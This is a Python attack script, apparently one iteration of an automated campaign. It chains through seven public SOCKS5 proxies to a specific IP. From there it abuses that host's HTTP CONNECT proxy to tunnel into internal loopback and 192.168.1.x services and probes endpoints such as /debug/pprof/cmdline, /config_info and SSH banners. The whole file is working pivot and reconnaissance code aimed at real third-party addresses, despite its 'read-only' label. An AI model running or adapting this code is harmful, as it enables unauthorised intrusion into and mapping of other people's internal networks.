#!/usr/bin/env python3
"""Intent 9332: pipe_mapping 9281 revised — single-socket SOCKS5 handshake budget.

Root cause (fact 9325, run 51613615717): main() consumed the single open window
with a liveness socks5_open() and CLOSED it, then fire_window() opened a NEW
SOCKS connection per case (21 in parallel per window) -> all 285 records ended
with socks_err greet:b'' (257) / srep-short:b'' (28), socks_ok=0, hits=[].

This revision:
  1. NEVER closes a socks5_open() that succeeded.  The instant a socks5_open
     returns (hop SOCKS5 CONNECT to 124.64.9.117:8888 got SREP 0), we use THAT
     socket for the next destination payload, pipelined in ONE write
     (HTTP CONNECT + destination request, as #9276 proved works: 200 header then
     response bytes within <100 ms on the same socket).
  2. One socket = one destination (CONNECT tunnels it).  After the first response
     on the tunnel we send additional nonce variants (N1 vs N2, plus an identical
     N1 repeat) on the SAME tunnel to test whether the destination is a real
     service (nonce-dependent) or a destination-agnostic replay (constant bytes).
  3. Destinations are consumed from an ordered queue (3456 nonce first, then
     20001, 20002, 192.168.1.4:3456, 192.168.1.1:80, self 124.64.9.117:3456,
     127.0.0.1:1 closed control, 127.0.0.1:22 banner control, then stage-2
     read-only clue routes).
  4. Every window open, every case record (with arrivals / body_sha256 /
     body_preview) is logged as JSONL, and SUMMARY_9332 is printed at exit.

Read-only: SOCKS5 CONNECT, HTTP CONNECT, GET only.
"""
import json
import os
import socket
import struct
import time
import hashlib
import datetime
import sys
import threading

IP = "124.64.9.117"
PORT = 8888
HOPS = [("8.130.90.177", 999), ("47.91.29.151", 8585), ("47.116.126.57", 1080),
        ("139.224.195.153", 8000), ("39.102.213.50", 9080), ("8.148.24.225", 4000),
        ("121.43.154.123", 80)]
BASE = os.path.dirname(os.path.abspath(__file__)) if "__file__" in globals() else os.getcwd()
OUT = os.environ.get("OUT_JSONL", os.path.join(BASE, "results_9332.jsonl"))
DEADLINE = float(os.environ.get("DEADLINE_S", "1500"))
DRAIN_S = float(os.environ.get("DRAIN_S", "3.5"))
SOCKS_TO = float(os.environ.get("SOCKS_TO", "6.0"))
T0 = time.monotonic()
NONCE_BASE = "I9332_%d" % int(time.time())
lock = threading.Lock()
stats = {"windows": 0, "socks_ok": 0, "requests": 0, "records": 0, "handshakes": 0,
         "conn200": 0, "responses": 0}
_win_counter = [0]
_queue_lock = threading.Lock()


def now():
    return datetime.datetime.now(datetime.timezone.utc).isoformat()


def log_rec(rec):
    with lock:
        stats["records"] += 1
        with open(OUT, "a") as f:
            f.write(json.dumps(rec, ensure_ascii=False) + "\n")
    print("J9332 " + json.dumps(rec, ensure_ascii=False)[:1500], flush=True)


def recvn(s, n, t):
    d = b''
    s.settimeout(t)
    end = time.time() + t
    while len(d) < n and time.time() < end:
        try:
            x = s.recv(n - len(d))
        except Exception:
            break
        if not x:
            break
        d += x
    return d


def socks5_open(hop, timeout=SOCKS_TO):
    """SOCKS5 to hop -> CONNECT 124.64.9.117:8888. Returns socket or raises."""
    h, p = hop
    with lock:
        stats["handshakes"] += 1
    s = socket.create_connection((h, p), timeout=timeout)
    s.settimeout(timeout)
    s.sendall(b'\x05\x01\x00')
    g = recvn(s, 2, timeout)
    if g != b'\x05\x00':
        s.close()
        raise Exception('greet:' + repr(g[:4]))
    s.sendall(b'\x05\x01\x00\x01' + socket.inet_aton(IP) + struct.pack('!H', PORT))
    hd = recvn(s, 4, timeout)
    if len(hd) < 4:
        s.close()
        raise Exception('srep-short:' + repr(hd))
    if hd[1] != 0:
        s.close()
        raise Exception('srep:%d' % hd[1])
    if hd[3] == 1:
        recvn(s, 6, timeout)
    elif hd[3] == 4:
        recvn(s, 18, timeout)
    elif hd[3] == 3:
        n = recvn(s, 1, timeout)
        if n:
            recvn(s, n[0] + 2, timeout)
    return s


def drain_until(s, secs, maxbytes=262144):
    t0 = time.time()
    buf = b''
    arrivals = []
    err = None
    end = t0 + secs
    clen = None
    while len(buf) < maxbytes and time.time() < end:
        if clen is None and b'\r\n\r\n' in buf:
            parts = buf.split(b'\r\n\r\n')
            if len(parts) >= 2:
                h1 = parts[1].decode('latin1', 'replace')
                for line in h1.split('\r\n')[1:]:
                    if line.lower().startswith('content-length:'):
                        try:
                            clen = int(line.split(':', 1)[1].strip())
                        except Exception:
                            clen = -1
                        break
                if clen is None:
                    clen = -1
        if clen and clen > 0:
            parts = buf.split(b'\r\n\r\n')
            if len(parts) >= 3 and len(parts[2]) >= clen:
                break
        s.settimeout(max(0.05, end - time.time()))
        try:
            c = s.recv(8192)
        except (socket.timeout, TimeoutError):
            break
        except Exception as e:
            err = type(e).__name__ + ':' + str(e)[:60]
            break
        if not c:
            err = 'EOF'
            break
        arrivals.append([round(time.time() - t0, 3), len(c)])
        buf += c
    return {"len": len(buf), "arrivals": arrivals[:60], "err": err,
            "elapsed": round(time.time() - t0, 3), "raw": buf}


def parse_resp(buf):
    out = {}
    if b'\r\n\r\n' in buf:
        h0, _, rest = buf.partition(b'\r\n\r\n')
        out['conn_head'] = h0.decode('latin1', 'replace')[:200]
        out['conn_200'] = b' 200' in h0.split(b'\r\n')[0]
        out['conn_len'] = len(h0) + 4
        buf = rest
        out['dest_len'] = len(buf)
        if b'\r\n\r\n' in buf:
            h1, _, body = buf.partition(b'\r\n\r\n')
            out['dest_head'] = h1.decode('latin1', 'replace')[:1200]
            out['dest_status'] = h1.split(b'\r\n')[0].decode('latin1', 'replace')[:160]
            out['body_len'] = len(body)
            out['body_sha256'] = hashlib.sha256(body).hexdigest()
            out['body_preview'] = body[:400].decode('latin1', 'replace')
        else:
            out['dest_head'] = buf[:400].decode('latin1', 'replace')
            out['body_len'] = 0
    else:
        out['conn_head'] = buf[:200].decode('latin1', 'replace')
        out['conn_200'] = b' 200' in buf.split(b'\r\n')[0]
    return out


def C(hp):
    return ("CONNECT %s HTTP/1.1\r\nHost: %s\r\n\r\n" % (hp, hp)).encode()


def G(url, host):
    return ("GET %s HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\n\r\n" % (url, host)).encode()


def dests(nc1, nc2):
    """Ordered destination queue: (key, connect_host, follow-up requests on the tunnel)."""
    q = []
    q.append(("3456_n1", "127.0.0.1:3456", "/version?n=" + nc1,
              ["/version?n=" + nc2, "/version?n=" + nc1, "/about", "/config_info"]))
    q.append(("20001_n1", "127.0.0.1:20001", "/debug/pprof/?n=" + nc1,
              ["/debug/pprof/?n=" + nc2, "/api/v4/version", "/users/sign_in",
               "/explore/projects?n=" + nc1, "/debug/pprof/cmdline"]))
    q.append(("20002_n1", "127.0.0.1:20002", "/api/profile?n=" + nc1,
              ["/api/profile?n=" + nc2, "/api/v4/version", "/users/sign_in"]))
    q.append(("d_19216814_3456", "192.168.1.4:3456", "/version?n=" + nc1, ["/version?n=" + nc2]))
    q.append(("d_19216811_80", "192.168.1.1:80", "/?n=" + nc1, ["/?n=" + nc2]))
    q.append(("d_self_3456", IP + ":3456", "/version?n=" + nc1, ["/version?n=" + nc2]))
    q.append(("d_127_1", "127.0.0.1:1", "/?n=" + nc1, None))
    q.append(("d_127_22", "127.0.0.1:22", None, None))
    return q


def fire_on_socket(s, hop, wtag, key, host, first_path, follow_paths):
    """Use the ALREADY-OPEN socks_ok socket: pipelined CONNECT + first request in one write,
    then follow-up GETs on the same tunnel (nonce compare / stage-2 clues)."""
    rec = {"hop": "%s:%d" % hop, "case": key, "ts": now(), "wtag": wtag, "socks_ok": True,
           "dest": host}
    try:
        payload = C(host) + (G(first_path, host) if first_path else b"")
        rec["payload_len"] = len(payload)
        rec["payload_sha"] = hashlib.sha256(payload).hexdigest()[:16]
        t0 = time.time()
        s.sendall(payload)
        rec["t_sent"] = round(time.time() - t0, 3)
        r = drain_until(s, DRAIN_S)
        raw = r.pop("raw")
        rec.update(r)
        rec.update(parse_resp(raw))
        rec["head_preview"] = raw[:300].decode('latin1', 'replace')
        if rec.get("conn_200"):
            with lock:
                stats["conn200"] += 1
        if rec.get("dest_len", 0) > 0:
            with lock:
                stats["responses"] += 1
        with lock:
            stats["requests"] += 1
        log_rec(rec)
        # follow-up requests on the same tunnel (same destination)
        if follow_paths and r.get("err") != 'EOF':
            for j, path in enumerate(follow_paths):
                fr = {"hop": "%s:%d" % hop, "case": key + "_f%d" % j, "ts": now(),
                      "wtag": wtag, "socks_ok": True, "dest": host, "path": path,
                      "tunnel": True}
                try:
                    t0 = time.time()
                    s.sendall(G(path, host))
                    fr["t_sent"] = round(time.time() - t0, 3)
                    r2 = drain_until(s, min(DRAIN_S, 2.5))
                    raw2 = r2.pop("raw")
                    fr.update(r2)
                    if b'\r\n\r\n' in raw2:
                        h1, _, body = raw2.partition(b'\r\n\r\n')
                        fr["dest_head"] = h1.decode('latin1', 'replace')[:800]
                        fr["dest_status"] = h1.split(b'\r\n')[0].decode('latin1', 'replace')[:160]
                        fr["body_len"] = len(body)
                        fr["body_sha256"] = hashlib.sha256(body).hexdigest()
                        fr["body_preview"] = body[:300].decode('latin1', 'replace')
                    else:
                        fr["body_len"] = 0
                        fr["dest_head"] = raw2[:300].decode('latin1', 'replace')
                    with lock:
                        stats["requests"] += 1
                        if fr.get("body_len", 0) > 0:
                            stats["responses"] += 1
                    log_rec(fr)
                    if r2.get("err") == 'EOF':
                        break
                except Exception as e:
                    fr["err"] = type(e).__name__ + ':' + str(e)[:80]
                    log_rec(fr)
                    break
    except Exception as e:
        rec["err"] = type(e).__name__ + ':' + str(e)[:80]
        log_rec(rec)


def hop_worker(hop, deadline):
    """Per-hop loop: poll socks5_open; whenever it succeeds use that socket for
    the next destination in queue (never close immediately)."""
    q = dests(NONCE_BASE + "_h", NONCE_BASE + "_h2")
    qi = [0]
    while time.time() < deadline:
        try:
            s = socks5_open(hop, SOCKS_TO)
        except Exception:
            time.sleep(0.02)
            continue
        # window: socks5_open succeeded (hop greeted + SREP 0 to 8888)
        with lock:
            stats["socks_ok"] += 1
            stats["windows"] += 1
            _win_counter[0] += 1
            w = _win_counter[0]
        wtag = "%s:%d|w%d|%s" % (hop[0], hop[1], w, now())
        nc1 = "%s_w%d_a" % (NONCE_BASE, w)
        nc2 = "%s_w%d_b" % (NONCE_BASE, w)
        qq = dests(nc1, nc2)
        with _queue_lock:
            idx = qi[0]
            qi[0] = (qi[0] + 1) % len(qq)
        key, host, first_path, follow = qq[idx % len(qq)]
        print("WINDOW9332 " + json.dumps({"wtag": wtag, "idx": idx, "key": key,
                                         "n1": nc1, "n2": nc2,
                                         "t": round(time.monotonic() - T0, 1)}), flush=True)
        fire_on_socket(s, hop, wtag, key, host, first_path, follow)
        try:
            s.close()
        except Exception:
            pass


def main():
    print("START9332 " + json.dumps({"nonce_base": NONCE_BASE, "deadline_s": DEADLINE,
                                     "hops": ["%s:%d" % h for h in HOPS],
                                     "out": OUT, "ts": now()}), flush=True)
    deadline = time.time() + DEADLINE
    ths = [threading.Thread(target=hop_worker, args=(hp, deadline), daemon=True) for hp in HOPS]
    for t in ths:
        t.start()
    for t in ths:
        t.join(timeout=max(1.0, deadline - time.time() + 15))
    recs = []
    try:
        for line in open(OUT):
            try:
                recs.append(json.loads(line))
            except Exception:
                pass
    except Exception:
        pass
    summary = {"nonce_base": NONCE_BASE, "windows": stats["windows"], "socks_ok": stats["socks_ok"],
               "handshakes": stats["handshakes"], "requests": stats["requests"],
               "records": stats["records"], "conn200": stats["conn200"],
               "responses": stats["responses"],
               "elapsed_s": round(time.monotonic() - T0, 1),
               "hits": [{"hop": r.get("hop"), "case": r.get("case"), "wtag": r.get("wtag"),
                         "len": r.get("len"), "dest_len": r.get("dest_len"),
                         "dest_status": r.get("dest_status"),
                         "body_len": r.get("body_len"), "body_sha256": r.get("body_sha256"),
                         "body_preview": (r.get("body_preview") or "")[:200],
                         "err": r.get("err")}
                        for r in recs if r.get("dest_len", 0) and r.get("dest_len", 0) > 0]}
    print("SUMMARY_9332 " + json.dumps(summary, ensure_ascii=False)[:20000], flush=True)


if __name__ == "__main__":
    main()
